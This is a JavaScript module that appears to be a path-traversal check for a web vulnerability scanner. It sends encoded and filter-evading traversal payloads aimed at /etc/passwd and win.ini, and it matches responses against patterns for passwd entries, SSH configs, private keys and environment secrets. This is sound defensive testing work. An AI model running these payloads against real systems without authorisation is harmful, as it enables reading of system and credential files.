'use strict';

const MARKERS = [
  { re: /root:[x*]:0:0:/, label: 'Linux /etc/passwd' },
  { re: /\[extensions\]/i, label: 'Windows win.ini' },
  { re: /\[fonts\]/i, label: 'Windows win.ini [fonts]' },
  { re: /PermitRootLogin\s+(yes|no|prohibit-password)/i, label: 'sshd_config' },
  { re: /BEGIN (OPENSSH|RSA|EC) PRIVATE KEY/, label: 'private key material' },
  { re: /^\s*(server_name|listen|root)\s+\S+/m, label: 'nginx/apache config' },
  { re: /APP_ENV=|DB_PASSWORD=|SECRET_KEY=/i, label: 'process environment' },
];

module.exports = {
  id: 'lfi-traversal',
  name: 'Local file inclusion / path traversal',
  category: 'Injection',
  severity: 'High',
  proofVersion: 2,
  description: 'Feeds traversal payloads into a file parameter and looks for known file markers. Includes the encoded and filter-evasion variants that slip past a single strip or decode pass.',
  tags: ['lfi', 'traversal', 'file-read'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/lfi', placeholder: '/download' },
    { name: 'param', label: 'Parameter', default: 'file', placeholder: 'file' },
  ],
  async run(ctx) {
      const path = String(ctx.params.path || '/lfi');
      const param = String(ctx.params.param || 'file');

      const send = async (payload) => {
        const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(payload)}`;
        return ctx.http(url);
      };

      /* Negative control: the markers must be absent before any traversal is
         sent. `root:x:0:0` appears on documentation pages, in container images
         that ship a sample passwd, and in error text that quotes the file it
         failed to open. A marker already in the baseline is page furniture. */
      const base = await send('nexus-baseline');
      if (!base.ok) { ctx.log(`baseline request failed: ${base.error}`); return; }
      if (typeof ctx.control === 'function') ctx.control('control:traversal-markers-absent-from-baseline');
      const baseHit = MARKERS.find((marker) => marker.re.test(base.body));
      if (baseHit) {
        ctx.log(`the baseline already contains ${baseHit.label}; the marker is page content, not a file read`);
        return;
      }
      ctx.log(`baseline -> ${base.status}, no traversal marker present`);

      const payloads = [
        '../../../../etc/passwd',
        '....//....//....//etc/passwd',
        '..%2f..%2f..%2f..%2fetc%2fpasswd',
        '../../../../windows/win.ini',
        '/etc/passwd',
        '..%252f..%252f..%252fetc%252fpasswd',
      ];
      for (const payload of payloads) {
        const res = await send(payload);
        if (!res.ok) { ctx.log(`${payload}: ${res.error}`); continue; }
        const hit = MARKERS.find((marker) => marker.re.test(res.body));
        ctx.log(`${payload} → ${res.status}${hit ? ` · ${hit.label}` : ''}`);
        if (!hit) continue;
        ctx.finding({
          severity: 'High',
          title: `Path traversal in "${param}" (${hit.label})`,
          endpoint: res.url,
          param,
          payload,
          confidence: 'confirmed',
          evidence: {
            status: res.status,
            marker: hit.label,
            control: { value: 'nexus-baseline', status: base.status, markerPresent: false, meaning: 'the marker appears only when a traversal path is supplied' },
            sample: String(res.body).slice(0, 500),
          },
        });
        return;
      }
    },
};
